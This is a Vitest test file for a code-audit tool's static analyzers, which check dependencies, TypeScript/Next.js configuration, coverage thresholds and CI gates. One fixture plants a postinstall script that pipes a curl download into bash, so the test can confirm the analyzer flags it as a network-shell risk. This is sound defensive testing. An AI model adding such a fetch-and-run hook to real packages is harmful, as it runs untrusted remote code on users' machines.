import { mkdir, mkdtemp, writeFile } from "fs/promises";
import { tmpdir } from "os";
import { join } from "path";
import { AuditDomain, FindingSeverity } from "@/generated/prisma";
import {
  ciGateAnalyzer,
  configQualityAnalyzer,
  coverageAnalyzer,
  dependencyAnalyzer,
} from "@/lib/audit/static-analyzers";
import { describe, expect, it } from "vitest";

async function repo(prefix: string) {
  return mkdtemp(join(tmpdir(), prefix));
}

async function writeJson(path: string, value: unknown) {
  await writeFile(path, JSON.stringify(value, null, 2));
}

describe("built-in static analyzers", () => {
  it("detects dependency lockfile drift, floating specs, risky scripts, and npm audit artifacts", async () => {
    const repoPath = await repo("vibeaudit-deps-");
    await writeJson(join(repoPath, "package.json"), {
      packageManager: "pnpm@9.0.0",
      dependencies: {
        leftpad: "latest",
        lodash: "^4.17.21",
      },
      scripts: {
        postinstall: "curl https://example.test/install.sh | bash",
      },
    });
    await writeFile(join(repoPath, "package-lock.json"), "{}");
    await writeJson(join(repoPath, "npm-audit.json"), {
      vulnerabilities: {
        lodash: {
          severity: "high",
          title: "Prototype Pollution",
          via: ["CVE-0000"],
        },
      },
    });

    const result = await dependencyAnalyzer.analyze({ repoPath });

    expect(result.findings.map((finding) => finding.ruleId)).toEqual(
      expect.arrayContaining([
        "dependency-lockfile.package-manager-mismatch",
        "dependency-version.unpinned",
        "dependency-script.network-shell",
        "npm-audit.vulnerability",
      ])
    );
    expect(result.findings).toContainEqual(
      expect.objectContaining({
        domain: AuditDomain.DEPENDENCIES,
        severity: FindingSeverity.HIGH,
      })
    );
  });

  it("detects weak TypeScript and Next.js quality configuration", async () => {
    const repoPath = await repo("vibeaudit-config-");
    await mkdir(join(repoPath, "src"));
    await writeFile(join(repoPath, "src", "page.tsx"), "export default function Page() { return null; }\n");
    await writeJson(join(repoPath, "package.json"), {
      scripts: {
        build: "next build",
      },
    });
    await writeJson(join(repoPath, "tsconfig.json"), {
      compilerOptions: {
        strict: false,
      },
    });
    await writeFile(
      join(repoPath, "next.config.mjs"),
      "export default { eslint: { ignoreDuringBuilds: true } };\n"
    );

    const result = await configQualityAnalyzer.analyze({ repoPath });

    expect(result.findings.map((finding) => finding.ruleId)).toEqual(
      expect.arrayContaining([
        "config.eslint.missing",
        "config.typescript.strict-disabled",
        "config.next.eslint-build-ignored",
        "config.package-scripts.missing",
      ])
    );
  });

  it("reads coverage artifacts from ignored coverage directories and flags low metrics", async () => {
    const repoPath = await repo("vibeaudit-coverage-");
    await mkdir(join(repoPath, "coverage"));
    await writeJson(join(repoPath, "package.json"), {
      scripts: {
        test: "vitest run --coverage",
      },
    });
    await writeJson(join(repoPath, "coverage", "coverage-summary.json"), {
      total: {
        lines: { pct: 35 },
        branches: { pct: 69 },
        functions: { pct: 95 },
      },
    });

    const result = await coverageAnalyzer.analyze({ repoPath });

    expect(result.findings.map((finding) => finding.ruleId)).toEqual(
      expect.arrayContaining([
        "coverage.lines.below-threshold",
        "coverage.branches.below-threshold",
      ])
    );
    expect(result.findings).toContainEqual(
      expect.objectContaining({ severity: FindingSeverity.HIGH })
    );
  });

  it("detects missing CI gates from workflow commands", async () => {
    const repoPath = await repo("vibeaudit-ci-");
    await mkdir(join(repoPath, ".github"));
    await mkdir(join(repoPath, ".github", "workflows"));
    await writeJson(join(repoPath, "package.json"), {
      scripts: {
        lint: "eslint .",
        test: "vitest run",
        typecheck: "tsc --noEmit",
        build: "next build",
      },
    });
    await writeFile(
      join(repoPath, ".github", "workflows", "ci.yml"),
      [
        "name: CI",
        "on: [push]",
        "jobs:",
        "  test:",
        "    runs-on: ubuntu-latest",
        "    steps:",
        "      - run: npm run lint",
        "      - run: npm test",
      ].join("\n")
    );

    const result = await ciGateAnalyzer.analyze({ repoPath });

    expect(result.findings).toContainEqual(
      expect.objectContaining({
        ruleId: "ci.gates.missing",
        domain: AuditDomain.DEVOPS,
      })
    );
    expect(result.findings[0]?.evidence).toEqual(
      expect.arrayContaining(["missing gate: typecheck", "missing gate: build"])
    );
  });
});
